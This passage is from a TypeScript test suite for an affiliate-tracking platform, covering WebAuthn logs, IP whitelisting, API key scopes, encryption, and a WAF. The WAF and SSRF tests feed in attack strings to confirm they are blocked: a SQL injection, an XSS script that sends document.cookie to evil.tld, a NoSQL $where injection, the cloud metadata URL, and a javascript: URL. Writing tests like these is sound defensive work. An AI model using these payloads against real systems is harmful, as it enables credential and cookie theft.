      failureReason: null,
      timestamp: '2026-10-18T17:30:52Z',
    },
    {
      id: 'BIO-9927',
      email: 'admin@crosx.io',
      actorName: 'Administrator (Operations Administrator)',
      credentialType: 'YubiKey 5C NFC' as const,
      authenticatorAttachment: 'cross-platform' as const,
      credentialId: 'cred_yk5c_7712_b81e',
      aaguid: '2fc0579f-8113-47ea-b116-bb5a8db9202a',
      status: 'verified' as const,
      userVerification: 'pin_verified (Hardware FIDO2 PIN)' as const,
      signCount: 18,
      deviceIdentifier: 'macOS 15.2 · Safari 18 · YUBIKEY-5C-7712',
      ipAddress: '103.21.244.14',
      location: 'Mumbai, IN',
      rpId: 'crosx.io',
      failureReason: null,
      timestamp: '2026-10-18T11:04:25Z',
    },
  ];

  const allAdminLogs = getBiometricAuditLogsForAdmin(
    sampleBiometricLogs,
    [],
    'admin@crosx.io',
    'all'
  );
  assert.equal(allAdminLogs.length, 5);
  assert.equal(allAdminLogs[0].id, 'BIO-9942');

  const platformOnly = getBiometricAuditLogsForAdmin(
    sampleBiometricLogs,
    [],
    'admin@crosx.io',
    'platform'
  );
  assert.equal(platformOnly.length, 2);
  assert.equal(
    platformOnly.every((e) => e.authenticatorAttachment === 'platform'),
    true
  );

  const hardwareOnly = getBiometricAuditLogsForAdmin(
    sampleBiometricLogs,
    [],
    'admin@crosx.io',
    'cross-platform'
  );
  assert.equal(hardwareOnly.length, 3);
  assert.equal(
    hardwareOnly.every((e) => e.authenticatorAttachment === 'cross-platform'),
    true
  );

  const failedOnly = getBiometricAuditLogsForAdmin(
    sampleBiometricLogs,
    [],
    'admin@crosx.io',
    'failed'
  );
  assert.equal(failedOnly.length, 1);
  assert.equal(failedOnly[0].id, 'BIO-9935');

  const summary = summarizeBiometricAuditLogs(allAdminLogs);
  assert.equal(summary.totalEvents, 5);
  assert.equal(summary.verifiedCount, 4);
  assert.equal(summary.failedCount, 1);
  assert.equal(summary.platformPasskeyCount, 2);
  assert.equal(summary.hardwareKeyCount, 3);
  assert.equal(summary.cloneAnomalyDetected, false);
});

test('buildWebAuthnCreationChallenge and getRegisteredSecurityKeysForAdmin validate WebAuthn creation parameters and filter keys for the current admin', async () => {
  const {
    buildWebAuthnCreationChallenge,
    getRegisteredSecurityKeysForAdmin,
  } = await import('./auth-rbac.ts');

  const sampleKeys = [
    {
      id: 'KEY-FIDO-901',
      email: 'admin@crosx.io',
      keyNickname: 'YubiKey 5C NFC · Primary Operations Vault',
      credentialType: 'YubiKey 5C NFC' as const,
      authenticatorAttachment: 'cross-platform' as const,
      credentialId: 'cred_yk5c_7712_b81e',
      aaguid: '2fc0579f-8113-47ea-b116-bb5a8db9202a',
      transports: ['usb' as const, 'nfc' as const],
      attestationFormat: 'packed' as const,
      publicKeyFingerprint: 'SHA256:9f:4a:1c:88:e2:7b:04:d1:53:a9:20:c4',
      signCount: 19,
      status: 'active' as const,
      registeredAt: '2026-09-12T10:00:00Z',
      lastUsedAt: '2026-10-19T08:15:44Z',
    },
    {
      id: 'KEY-FIDO-902',
      email: 'admin@crosx.io',
      keyNickname: 'MacBook Pro Touch ID · Secure Enclave',
      credentialType: 'Touch ID Secure Enclave' as const,
      authenticatorAttachment: 'platform' as const,
      credentialId: 'cred_fido2_9286_a4f9',
      aaguid: 'fbfc3007-154e-4ecc-8c0b-6e020557d7bd',
      transports: ['internal' as const],
      attestationFormat: 'apple' as const,
      publicKeyFingerprint: 'SHA256:3e:71:b0:5c:94:12:8a:f6:0d:29:e1:77',
      signCount: 42,
      status: 'active' as const,
      registeredAt: '2026-08-04T14:20:00Z',
      lastUsedAt: '2026-10-19T09:42:18Z',
    },
  ];

  const adminKeys = getRegisteredSecurityKeysForAdmin(
    sampleKeys,
    'admin@crosx.io'
  );
  assert.equal(adminKeys.length, 2);
  assert.equal(adminKeys[0].id, 'KEY-FIDO-901');

  const invalidShort = buildWebAuthnCreationChallenge({
    email: 'admin@as.crosx.in',
    fullName: 'Administrator',
    keyNickname: 'ab',
    credentialType: 'YubiKey 5C NFC',
    authenticatorAttachment: 'cross-platform',
  });
  assert.equal(invalidShort.valid, false);
  assert.equal(Boolean(invalidShort.error), true);

  const validYubi = buildWebAuthnCreationChallenge({
    email: 'admin@as.crosx.in',
    fullName: 'Administrator',
    keyNickname: 'Primary Vault YubiKey 5C NFC',
    credentialType: 'YubiKey 5C NFC',
    authenticatorAttachment: 'cross-platform',
    rpId: 'crosmo.crosx.in',
    seedSuffix: 'a1b2',
  });
  assert.equal(validYubi.valid, true);
  assert.equal(validYubi.rpId, 'crosmo.crosx.in');
  assert.deepEqual(validYubi.transports, ['usb', 'nfc']);
  assert.equal(validYubi.credentialId.startsWith('cred_yk5c_'), true);
  assert.equal(validYubi.publicKeyFingerprint.startsWith('SHA256:'), true);
});

test('validateProfileAvatarUpload and buildPresetAvatarSvgDataUrl validate Profile DP uploads and generate crisp SVG emblem avatars', async () => {
  const {
    validateProfileAvatarUpload,
    buildPresetAvatarSvgDataUrl,
  } = await import('./auth-rbac.ts');

  const presetSvgUrl = buildPresetAvatarSvgDataUrl('Administrator', 'crimson');
  assert.equal(presetSvgUrl.startsWith('data:image/svg+xml;base64,'), true);

  const validDp = validateProfileAvatarUpload({
    dataUrl: presetSvgUrl,
    mimeType: 'image/svg+xml',
  });
  assert.equal(validDp.valid, true);
  assert.equal(validDp.mimeType, 'image/svg+xml');

  const invalidDp = validateProfileAvatarUpload({
    dataUrl: 'https://invalid-url.example/not-a-data-url.png',
  });
  assert.equal(invalidDp.valid, false);
  assert.equal(Boolean(invalidDp.error), true);
});

test('backend-tracking-engine enforces CIDR IP whitelist matching, SSRF callback URL guard, and API key scope verification', async () => {
  const {
    isIpMatchingCidrOrExact,
    verifyPostbackIpWhitelist,
    validateSafeOutboundCallbackUrl,
    verifyProvisionedApiKey,
    applyBackendStoreAction,
    createEmptyBackendStore,
  } = await import('./backend-tracking-engine.ts');

  const store = createEmptyBackendStore();

  assert.equal(isIpMatchingCidrOrExact('185.220.101.42', '185.220.101.0/24'), true);
  assert.equal(isIpMatchingCidrOrExact('185.220.102.10', '185.220.101.0/24'), false);
  assert.equal(isIpMatchingCidrOrExact('34.102.136.180', '34.102.136.180/32'), true);

  await applyBackendStoreAction(
    'add_ip_whitelist',
    {
      id: 'IP-102',
      ipAddress: '185.220.101.0/24',
      description: 'Attribution Webhook Cluster',
      environment: 'Production',
      status: 'active',
      addedDate: '2026-10-19',
    },
    store
  );

  const allowedIp = verifyPostbackIpWhitelist('185.220.101.42', store.ipWhitelist);
  assert.equal(allowedIp.allowed, true);
  assert.equal(allowedIp.matchedCidr, '185.220.101.0/24');

  const deniedIp = verifyPostbackIpWhitelist('203.0.113.99', store.ipWhitelist);
  assert.equal(deniedIp.allowed, false);

  const safeCallback = validateSafeOutboundCallbackUrl('https://callbacks.partner-network.example/postback');
  assert.equal(safeCallback.valid, true);

  const ssrfLoopback = validateSafeOutboundCallbackUrl('http://127.0.0.1:8080/internal');
  assert.equal(ssrfLoopback.valid, false);

  const ssrfMetadata = validateSafeOutboundCallbackUrl('http://169.254.169.254/latest/meta-data/');
  assert.equal(ssrfMetadata.valid, false);

  process.env.API_KEY_PEPPER = 'test_api_key_pepper_secret_32_bytes_minimum_value';
  process.env.CROSX_SESSION_SECRET = 'test_session_secret_32_characters_minimum_length';

  await applyBackendStoreAction(
    'register_api_key',
    {
      record: {
        id: 'KEY-901',
        name: 'Production Ingest Key',
        prefix: 'cx_live_98a7',
        maskedKey: 'cx_live_98a7••••dcba',
        environment: 'live',
        scopes: ['campaigns:read', 'clicks:write', 'conversions:write', 'postbacks:trigger'],
        status: 'active',
        createdAt: '2026-10-19',
        lastUsed: 'Never',
      },
      rawSecret: 'cx_live_98a7b6c5d4e3f2a10987654321fedcba',
    },
    store
  );

  await applyBackendStoreAction(
    'register_api_key',
    {
      record: {
        id: 'KEY-902',
        name: 'Read-Only Key',
        prefix: 'cx_test_1122',
        maskedKey: 'cx_test_1122••••eeff',
        environment: 'sandbox',
        scopes: ['campaigns:read', 'reports:read'],
        status: 'active',
        createdAt: '2026-10-19',
        lastUsed: 'Never',
      },
      rawSecret: 'cx_test_11223344556677889900aabbccddeeff',
    },
    store
  );

  const validKey = await verifyProvisionedApiKey(
    'Bearer cx_live_98a7b6c5d4e3f2a10987654321fedcba',
    'campaigns:read',
    store
  );
  assert.equal(validKey.valid, true);
  assert.equal(validKey.keyRecord?.id, 'KEY-901');

  const forgedPrefixKey = await verifyProvisionedApiKey(
    'Bearer cx_live_98a7_forged_prefix_guess',
    'campaigns:read',
    store
  );
  assert.equal(forgedPrefixKey.valid, false);

  const serverCreatedRes = await applyBackendStoreAction(
    'create_api_key',
    {
      name: 'Server CSPRNG Key',
      environment: 'live',
      scopes: ['payments:write'],
    },
    store
  );
  assert.equal(serverCreatedRes.ok, true);
  const createdPayload = serverCreatedRes.data as {
    record: { id: string };
    rawSecret: string;
  };
  assert.equal(typeof createdPayload.rawSecret, 'string');
  assert.equal(createdPayload.rawSecret.length >= 64, true);
  const verifiedServerKey = await verifyProvisionedApiKey(
    `Bearer ${createdPayload.rawSecret}`,
    'payments:write',
    store
  );
  assert.equal(verifiedServerKey.valid, true);

  const insufficientScope = await verifyProvisionedApiKey(
    'Bearer cx_test_11223344556677889900aabbccddeeff',
    'conversions:write',
    store
  );
  assert.equal(insufficientScope.valid, false);
});

test('backend-tracking-engine processes click ingestion, submission intake, referral registration, and S2S postback conversion confirmation', async () => {
  const {
    processTrackingClickIngestion,
    processTrackingSubmissionIntake,
    processReferralRegistration,
    processTrackingPostbackIngestion,
    applyBackendStoreAction,
    createEmptyBackendStore,
  } = await import('./backend-tracking-engine.ts');
  const { DEFAULT_ADVANCED_OPTIONS } = await import('./crosx-logic.ts');

  const store = createEmptyBackendStore();
  await applyBackendStoreAction(
    'add_ip_whitelist',
    {
      id: 'IP-102',
      ipAddress: '185.220.101.0/24',
      description: 'Attribution Webhook Cluster',
      environment: 'Production',
      status: 'active',
      addedDate: '2026-10-19',
    },
    store
  );
  await applyBackendStoreAction(
    'add_campaign',
    {
      id: 'CMP-8492',
      offerId: 'OFR-8492',
      name: 'Vanguard NeoBank Premier Card',
      brand: 'Vanguard Financial',
      category: 'Fintech',
      description: 'Instant Video KYC & Credit Card Activation',
      status: 'active',
      startDate: '2026-09-01',
      endDate: '2026-12-31',
      totalCap: 10000,
      unlimitedCap: false,
      logoAsset: null,
      trackingMethod: 'S2S',
      trackingUrl: 'https://trk.crosx.internal/v2/s2s/click?offer_id=OFR-8492&c={c}&x={x}&event={event}',
      clickTrackingEnabled: true,
      conversionTrackingEnabled: true,
      attributionWindowDays: 30,
      attributionModel: 'last_touch',
      conversionEvents: [
        {
          id: 'evt_vanguard_kyc',
          name: 'Video KYC Approved',
          identifier: 'kyc_approved',
          description: 'Video KYC completed',
          active: true,
          payoutMappingInr: 5712,
        },
      ],
      eventAlerts: [],
      templateId: 'TPL-401',
      payoutType: 'CPA',
      advertiserPayout: 7728,
      payoutAmount: 5712,
      referralPayout: 420,
      currency: 'INR',
      exchangeRateToInr: 1,
      payableEventId: 'kyc_approved',
      conversionCondition: 'Video KYC Approved',
      dailyCap: 800,
      advancedOptions: {
        ...DEFAULT_ADVANCED_OPTIONS,
        referralFeaturesEnabled: true,
        referralLinkedEventId: 'kyc_approved',
      },
      clicks: 0,
      conversions: 0,
      revenue: 0,
      payoutTotal: 0,
      createdAt: '2026-10-19',
    },
    store
  );

  const clickRes = await processTrackingClickIngestion(
    {
      campaignId: 'CMP-8492',
      upiId: 'engine.tester@okaxis',
      subId: 'SUB-ENGINE-01',
      ip: '185.220.101.55',
      userAgent: 'CrosX-Test/2.0',
    },
    store
  );
  assert.equal(clickRes.ok, true);
  assert.equal(clickRes.statusCode, 200);
  assert.equal(Boolean(clickRes.click?.clickId), true);

  const subRes = await processTrackingSubmissionIntake(
    {
      campaignId: 'CMP-8492',
      userName: 'Engine Tester',
      mobileNumber: '+91 98111 22333',
      upiId: 'engine.tester@okaxis',
      subId: 'SUB-ENGINE-01',
      clickId: clickRes.click?.clickId,
      ipAddress: '185.220.101.55',
      userAgent: 'CrosX-Test/2.0',
    },
    store
  );
  assert.equal(subRes.ok, true);
  assert.equal(subRes.submission?.status, 'pending');

  const selfRefBlocked = await processReferralRegistration(
    {
      campaignId: 'CMP-8492',
      referrerUpi: 'engine.tester@okaxis',
      referredUpi: 'ENGINE.TESTER@okaxis',
    },
    store
  );
  assert.equal(selfRefBlocked.ok, false);
  assert.equal(selfRefBlocked.statusCode, 422);

  const validRef = await processReferralRegistration(
    {
      campaignId: 'CMP-8492',
      referrerUpi: 'referrer.partner@hdfcbank',
      referredUpi: 'engine.tester@okaxis',
      referredUser: 'Engine Tester',
    },
    store
  );
  assert.equal(validRef.ok, true);
  assert.equal(validRef.referral?.status, 'pending');

  const postbackRes = await processTrackingPostbackIngestion(
    {
      protocol: 'S2S',
      mode: 'production',
      clickId: clickRes.click?.clickId,
      campaignId: 'CMP-8492',
      offerId: 'OFR-8492',
      event: 'kyc_approved',
      payout: 5712,
      status: 'approved',
      txnId: `TXN-ENGINE-${Date.now()}`,
      upiId: 'engine.tester@okaxis',
      subId: 'SUB-ENGINE-01',
      ip: '185.220.101.55',
      enforceIpWhitelist: true,
    },
    store
  );

  assert.equal(postbackRes.ok, true);
  assert.equal(postbackRes.statusCode, 200);
  assert.equal(postbackRes.conversion?.status, 'approved');
  assert.equal(postbackRes.matchedSubmissionId, subRes.submission?.id);
  assert.equal(postbackRes.unlockedReferralId, validRef.referral?.id);

  const updatedSub = store.submissions.find((s) => s.id === subRes.submission?.id);
  const updatedRef = store.referrals.find((r) => r.id === validRef.referral?.id);
  assert.equal(updatedSub?.status, 'verified');
  assert.equal(updatedRef?.conversionCompleted, true);
  assert.equal(updatedRef?.status, 'approved');
});

test('security-shield enforces AES-256-GCM authenticated encryption, HMAC-SHA256 click/postback signing, scrypt password hashing, SQLi/XSS/NoSQLi WAF blocking, anti-DDoS rate limiting, and anti-fake-conversion protection', async () => {
  const {
    encryptPayloadAes256Gcm,
    decryptPayloadAes256Gcm,
    signClickAttributionToken,
    verifyClickAttributionToken,
    computePostbackHmacSignature,
    verifyPostbackHmacSignature,
    inspectPayloadForMaliciousPatterns,
    evaluateRateLimitAndDdosShield,
    validateConversionIntegrityAgainstFakeEvents,
    hashAdminPasswordScrypt,
    verifyAdminPasswordScrypt,
  } = await import('./security-shield.ts');

  // 1. AES-256-GCM authenticated encryption & tamper rejection
  const secretMessage = JSON.stringify({
    campaignId: 'CMP-8492',
    txId: 'TX-9001',
    payoutInr: 1450,
  });
  const ciphertext = encryptPayloadAes256Gcm(secretMessage);
  assert.equal(ciphertext.startsWith('v1.'), true);
  assert.equal(decryptPayloadAes256Gcm(ciphertext), secretMessage);

  // Tampering with ciphertext must fail GCM tag verification and return null
  const tampered = `${ciphertext.slice(0, -4)}XXXX`;
  assert.equal(decryptPayloadAes256Gcm(tampered), null);

  // 1b. Scrypt password hashing & constant-time verification
  const passwordHash = hashAdminPasswordScrypt('CrosX#SuperSecure2026!');
  assert.equal(passwordHash.startsWith('scrypt$'), true);
  assert.equal(verifyAdminPasswordScrypt('CrosX#SuperSecure2026!', passwordHash), true);
  assert.equal(verifyAdminPasswordScrypt('WrongPassword!', passwordHash), false);

  // 2. Cryptographic click attribution token signing & verification
  const signedClick = signClickAttributionToken('CMP-8492', 1730000000000);
  assert.equal(signedClick.startsWith('cx_clk_'), true);
  assert.equal(verifyClickAttributionToken(signedClick, 'CMP-8492'), true);
  assert.equal(verifyClickAttributionToken(signedClick, 'CMP-9999'), false);
  assert.equal(verifyClickAttributionToken('cx_clk_forged_token', 'CMP-8492'), false);

  // 3. S2S Postback HMAC-SHA256 signature verification
  const sig = computePostbackHmacSignature({
    clickId: signedClick,
    campaignId: 'CMP-8492',
    offerId: 'OFR-8492',
    event: 'kyc_approved',
    txId: 'TX-9910',
    status: 'approved',
  });
  assert.equal(sig.length, 64);
  assert.equal(
    verifyPostbackHmacSignature(
      {
        clickId: signedClick,
        campaignId: 'CMP-8492',
        offerId: 'OFR-8492',
        event: 'kyc_approved',
        txId: 'TX-9910',
        status: 'approved',
      },
      sig
    ),
    true
  );
  assert.equal(
    verifyPostbackHmacSignature(
      {
        clickId: signedClick,
        campaignId: 'CMP-8492',
        offerId: 'OFR-8492',
        event: 'fake_inflated_event',
        txId: 'TX-9910',
        status: 'approved',
      },
      sig
    ),
    false
  );

  // 4. Deep SQL Injection, XSS, NoSQLi & Jammer WAF inspection
  const sqliCheck = inspectPayloadForMaliciousPatterns({
    clickId: "cx_123' UNION SELECT password FROM admin_profiles --",
  });
  assert.equal(sqliCheck.safe, false);
  assert.equal(sqliCheck.threatCategory, 'sqli');

  const xssCheck = inspectPayloadForMaliciousPatterns({
    userName: '<script>fetch("https://evil.tld?c="+document.cookie)</script>',
  });
  assert.equal(xssCheck.safe, false);
  assert.equal(xssCheck.threatCategory, 'xss');

  const protoCheck = inspectPayloadForMaliciousPatterns({
    filter: { $where: 'this.password.length > 0' },
  });
  assert.equal(protoCheck.safe, false);
  assert.equal(protoCheck.threatCategory, 'nosqli_proto');

  // 5. Anti-Fake Event & Anti-Fake Conversion guard
  const sampleCamp = {
    id: 'CMP-8492',
    offerId: 'OFR-8492',
    conversionEvents: [
      { id: 'EVT-1', name: 'KYC Approved', identifier: 'kyc_approved', payoutInr: 1200 },
    ],
  } as unknown as import('./crosx-logic').CampaignRecord;

  const fakeEventCheck = validateConversionIntegrityAgainstFakeEvents({
    mode: 'production',
    protocol: 'S2S',
    clickId: signedClick,
    campaignId: 'CMP-8492',
    offerId: 'OFR-8492',
    event: 'fake_scripter_event_999',
    txId: 'TX-FAKE-01',
    strictEventAllowlist: true,
    targetCampaign: sampleCamp,
  });
  assert.equal(fakeEventCheck.valid, false);
  assert.equal(fakeEventCheck.threatType, 'fake_event_blocked');

  // Default mode allows safe custom/random advertiser milestones (tracked at ₹0 unless payable)
  const customMilestoneCheck = validateConversionIntegrityAgainstFakeEvents({
    mode: 'production',
    protocol: 'GET',
    clickId: signedClick,
    campaignId: 'CMP-8492',
    offerId: 'OFR-8492',
    event: 'random_custom_milestone_01',
    txId: 'TX-CUSTOM-01',
    targetCampaign: sampleCamp,
  });
  assert.equal(customMilestoneCheck.valid, true);

  // 6. Sliding-Window Rate Limiter & Anti-DDoS Quarantine (stateless local state)
  const localRateLimitState = {};
  for (let i = 0; i < 15; i++) {
    const rl = evaluateRateLimitAndDdosShield('203.0.113.99', 'auth_login', 1000 + i, localRateLimitState);
    assert.equal(rl.allowed, true);
  }
  const blocked16th = evaluateRateLimitAndDdosShield('203.0.113.99', 'auth_login', 2000, localRateLimitState);
  assert.equal(blocked16th.allowed, false);
});

test('Full IPv4 and IPv6 validation, normalization, masking, and CIDR whitelist matching', async () => {
  const {
    isValidIPv4OrCIDR,
    normalizeClientIp,
    maskIpAddress,
    sanitizeMacroParam,
    parseFlexibleTimestamp,
  } = await import('./crosx-logic');
  const { isIpMatchingCidrOrExact } = await import('./backend-tracking-engine');

  // IPv4 + IPv6 validation (exact & CIDR)
  assert.equal(isValidIPv4OrCIDR('198.51.100.42'), true);
  assert.equal(isValidIPv4OrCIDR('185.220.101.0/24'), true);
  assert.equal(isValidIPv4OrCIDR('2001:db8::1'), true);
  assert.equal(isValidIPv4OrCIDR('2401:4900:1c2a:88b1::1'), true);
  assert.equal(isValidIPv4OrCIDR('2401:4900::/32'), true);
  assert.equal(isValidIPv4OrCIDR('::ffff:185.220.101.42'), true);
  assert.equal(isValidIPv4OrCIDR('2001:db8::/129'), false);
  assert.equal(isValidIPv4OrCIDR('{ip}'), false);

  // Normalization of bracketed IPv6, IPv4:port, XFF lists, IPv4-mapped IPv6, and unreplaced macros
  assert.equal(normalizeClientIp('[2001:db8::1]:443'), '2001:db8::1');
  assert.equal(normalizeClientIp('103.21.244.14:54321'), '103.21.244.14');
  assert.equal(normalizeClientIp('2401:4900::12, 10.0.0.1'), '2401:4900::12');
  assert.equal(normalizeClientIp('::ffff:185.220.101.42'), '185.220.101.42');
  assert.equal(normalizeClientIp('{ip}'), null);
  assert.equal(normalizeClientIp('not-an-ip'), null);

  // Dual-stack CIDR & exact matching (including canonical IPv6 equality & IPv4-mapped IPv6)
  assert.equal(isIpMatchingCidrOrExact('2001:0db8:0000:0000:0000:0000:0000:0001', '2001:db8::1'), true);
  assert.equal(isIpMatchingCidrOrExact('2401:4900:1c2a:88b1::99', '2401:4900::/32'), true);
  assert.equal(isIpMatchingCidrOrExact('2405:201::1', '2401:4900::/32'), false);
  assert.equal(isIpMatchingCidrOrExact('::ffff:185.220.101.99', '185.220.101.0/24'), true);

  // Masking works for both IPv4 & IPv6
  assert.equal(maskIpAddress('103.21.244.14', true), '103.21.244.xxx');
  assert.equal(maskIpAddress('2401:4900:1c2a:88b1::1', true), '2401:4900:1c2a:xxxx');

  // Macro sanitizer & flexible timestamp parser
  assert.equal(sanitizeMacroParam('{payout}'), '');
  assert.equal(sanitizeMacroParam('[ip]'), '');
  assert.equal(sanitizeMacroParam('rahul@okaxis'), 'rahul@okaxis');
  assert.equal(parseFlexibleTimestamp('{timestamp}'), null);
  assert.equal(parseFlexibleTimestamp('1735689600'), '2025-01-01T00:00:00.000Z');
});

test('Unified Postback auto-resolves campaign without offer_id and defaults missing payout, timestamp, and IPv4/IPv6 IP', async () => {
  const { processTrackingPostbackIngestion, createEmptyBackendStore } = await import(
    './backend-tracking-engine.ts'
  );
  const { DEFAULT_ADVANCED_OPTIONS } = await import('./crosx-logic.ts');

  const store = createEmptyBackendStore();
  store.campaigns = [
    {
      id: 'CMP-7701',
      offerId: 'OFR-7701',
      name: 'WealthBridge Demat Offer',
      brand: 'WealthBridge',
      category: 'Fintech',
      description: 'Demat account opening campaign',
      status: 'active',
      startDate: '2025-01-01',
      endDate: '2027-12-31',
      totalCap: 500,
      unlimitedCap: false,
      trackingMethod: 'S2S',
      trackingUrl: 'https://link.wealthbridgemedia.com/go?aff=82CE45E7&oId=36325&click_id={c}&sub1={x}',
      clickTrackingEnabled: true,
      conversionTrackingEnabled: true,
      attributionWindowDays: 30,
      attributionModel: 'last_touch',
      conversionEvents: [
        {
          id: 'evt-trade',
          name: 'Trade Complete',
          identifier: 'trade_complete',
          description: 'User completed 1st trade',
          active: true,
        },
      ],
      eventAlerts: [],
      templateId: 'TPL-1',
      payoutType: 'CPA',
      advertiserPayout: 850,
      payoutAmount: 500,
      referralPayout: 100,
      currency: 'INR',
      exchangeRateToInr: 1,
      payableEventId: 'trade_complete',
      conversionCondition: 'Complete 1st Trade',
      dailyCap: 500,
      advancedOptions: { ...DEFAULT_ADVANCED_OPTIONS },
      clicks: 1,
      conversions: 0,
      revenue: 0,
      payoutTotal: 0,
      createdAt: '2025-01-01',
    },
  ];
  store.clicks = [
    {
      id: 'CLK-7701',
      clickId: 'rahul.sharma@okaxis',
      campaignId: 'CMP-7701',
      offerId: 'OFR-7701',
      campaignName: 'WealthBridge Demat Offer',
      source: 'direct',
      subId: 'ref_amit@ybl',
      os: 'Android 15',
      country: 'IN',
      device: 'Mobile',
      ipAddress: '2401:4900:1c2a:88b1::42',
      timestamp: '2026-01-15T10:30:00.000Z',
    },
  ];

  // Client fires postback WITHOUT offer_id, with unreplaced {payout}, {ip}, {timestamp} macros, via GET protocol
  const res = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'rahul.sharma@okaxis',
      subId: '{x}',
      event: 'trade_complete',
      payout: '{payout}',
      clientIp: '{ip}',
      timestamp: '{timestamp}',
      ip: '2401:4900:1c2a:88b1::99',
    },
    store
  );

  assert.equal(res.ok, true);
  assert.equal(res.statusCode, 200);
  assert.equal(res.evaluation.normalizedEvent.campaignId, 'CMP-7701');
  assert.equal(res.evaluation.normalizedEvent.offerId, 'OFR-7701');
  assert.equal(res.evaluation.normalizedEvent.subId, 'ref_amit@ybl');
  // Payout defaults cleanly to campaign's Advertiser Payout (850) and User Payout (500)
  assert.equal(res.evaluation.normalizedEvent.payoutDefaultedFromCampaign, true);
  assert.equal(res.evaluation.normalizedEvent.advertiserPayoutInr, 850);
  assert.equal(res.evaluation.normalizedEvent.contractualPayoutInr, 500);
  assert.equal(res.conversion?.revenue, 850);
  assert.equal(res.conversion?.payout, 500);
  // Click & conversion timestamps default automatically
  assert.equal(res.evaluation.normalizedEvent.timestampDefaulted, true);
  assert.equal(res.evaluation.normalizedEvent.clickTimestampUtc, '2026-01-15T10:30:00.000Z');
  assert.ok(Date.parse(res.evaluation.normalizedEvent.timestampUtc) > 0);
  // IPv6 click IP is preserved seamlessly without failing or being overwritten with fake IPv4
  assert.equal(res.conversion?.ipAddress, '2401:4900:1c2a:88b1::42');

  // Outbound redirect MUST NEVER overwrite or replace advertiser's own offer_id / oId with CrosX internal Offer ID
  const { buildAdvertiserRedirectUrl } = await import('./crosx-logic.ts');
  const redirectUrl = buildAdvertiserRedirectUrl(
    {
      id: 'CMP-7701',
      offerId: 'OFR-7701',
      trackingMethod: 'S2S',
      trackingUrl: 'https://link.wealthbridgemedia.com/go?aff=82CE45E7&offer_id=36325',
    },
    'priya@okaxis',
    'ref_rohan@ybl'
  );
  assert.equal(redirectUrl.includes('offer_id=36325'), true);
  assert.equal(redirectUrl.includes('OFR-7701'), false);
  assert.equal(redirectUrl.includes('click_id=priya%40okaxis'), true);
  assert.equal(redirectUrl.includes('sub1=ref_rohan%40ybl'), true);

  // Inbound postback carrying advertiser's own external offer_id=36325 MUST STILL resolve our internal campaign & OFR-7701 via click_id
  store.clicks.push({
    id: 'CLK-7702',
    clickId: 'priya@okaxis',
    campaignId: 'CMP-7701',
    offerId: 'OFR-7701',
    campaignName: 'WealthBridge Demat Offer',
    source: 'direct',
    subId: 'ref_rohan@ybl',
    os: 'iOS 18',
    country: 'IN',
    device: 'Mobile',
    ipAddress: '103.21.244.88',
    timestamp: '2026-01-16T08:00:00.000Z',
  });
  const foreignOfferPostback = await processTrackingPostbackIngestion(
    {
      protocol: 'S2S',
      mode: 'production',
      clickId: 'priya@okaxis',
      offerId: '36325', // Advertiser's own offer ID, NOT CrosX OFR-7701
      event: 'trade_complete',
      ip: '103.21.244.88',
    },
    store
  );
  assert.equal(foreignOfferPostback.ok, true);
  assert.equal(foreignOfferPostback.statusCode, 200);
  assert.equal(foreignOfferPostback.conversion?.campaignId, 'CMP-7701');
  assert.equal(foreignOfferPostback.conversion?.offerId, 'OFR-7701');
});

test('Password Reset helpers parse Supabase recovery callbacks, evaluate strength checklist, and enforce safe /reset-password redirects', async () => {
  const {
    parsePasswordRecoveryUrlParams,
    evaluatePasswordStrengthChecklist,
    resolveSafePasswordResetRedirectUrl,
  } = await import('./auth-rbac.ts');

  // 1. Implicit hash recovery callback (#access_token=...&refresh_token=...&type=recovery)
  const implicit = parsePasswordRecoveryUrlParams(
    '',
    '#access_token=eyJ_abc_123&refresh_token=ref_456&type=recovery'
  );
  assert.equal(implicit.hasRecoveryCredentials, true);
  assert.equal(implicit.mode, 'implicit_token');
  assert.equal(implicit.accessToken, 'eyJ_abc_123');
  assert.equal(implicit.refreshToken, 'ref_456');

  // 2. OTP token_hash callback (?token_hash=...&type=recovery)
  const otp = parsePasswordRecoveryUrlParams(
    '?token_hash=pk_hash_987&type=recovery',
    ''
  );
  assert.equal(otp.hasRecoveryCredentials, true);
  assert.equal(otp.mode, 'token_hash');
  assert.equal(otp.tokenHash, 'pk_hash_987');

  // 3. PKCE code callback (?code=...)
  const pkce = parsePasswordRecoveryUrlParams('?code=pkce_code_xyz', '');
  assert.equal(pkce.hasRecoveryCredentials, true);
  assert.equal(pkce.mode, 'pkce_code');
  assert.equal(pkce.pkceCode, 'pkce_code_xyz');

  // 4. Expired / invalid link error callback
  const expired = parsePasswordRecoveryUrlParams(
    '',
    '#error=access_denied&error_code=otp_expired&error_description=Email+link+is+invalid+or+has+expired'
  );
  assert.equal(expired.hasRecoveryCredentials, false);
  assert.equal(expired.mode, 'error');
  assert.equal(expired.errorCode, 'otp_expired');
  assert.equal(
    expired.errorDescription,
    'Email link is invalid or has expired'
  );

  // 5. Empty callback defaults cleanly to 'none'
  const empty = parsePasswordRecoveryUrlParams('', '');
  assert.equal(empty.hasRecoveryCredentials, false);
  assert.equal(empty.mode, 'none');

  // 6. Enterprise password strength checklist & confirm password matching
  const weakCheck = evaluatePasswordStrengthChecklist('weak', 'weak');
  assert.equal(weakCheck.valid, false);
  assert.equal(weakCheck.label, 'Weak');
  assert.equal(weakCheck.passwordsMatch, true);

  const mismatchCheck = evaluatePasswordStrengthChecklist(
    'CrosX#Admin2026!',
    'Different#2026!'
  );
  assert.equal(mismatchCheck.valid, true);
  assert.equal(mismatchCheck.label, 'Enterprise Ready');
  assert.equal(mismatchCheck.passedCount, 5);
  assert.equal(mismatchCheck.passwordsMatch, false);

  const validCheck = evaluatePasswordStrengthChecklist(
    'CrosX#Admin2026!',
    'CrosX#Admin2026!'
  );
  assert.equal(validCheck.valid, true);
  assert.equal(validCheck.passwordsMatch, true);

  // 7. Safe redirect URL resolution blocks dangerous schemes and enforces /reset-password path
  assert.equal(
    resolveSafePasswordResetRedirectUrl('https://crosmo.crosx.in/anything'),
    'https://crosmo.crosx.in/reset-password'
  );
  assert.equal(
    resolveSafePasswordResetRedirectUrl('javascript:alert(1)', 'https://preview.crosx.in/login'),
    'https://preview.crosx.in/reset-password'
  );
  assert.equal(
    resolveSafePasswordResetRedirectUrl('', ''),
    'https://crosmo.crosx.in/reset-password'
  );
});

test('38. Profile update validation sanitizes inputs, rejects short names, and preserves fallbacks & 2FA state', async () => {
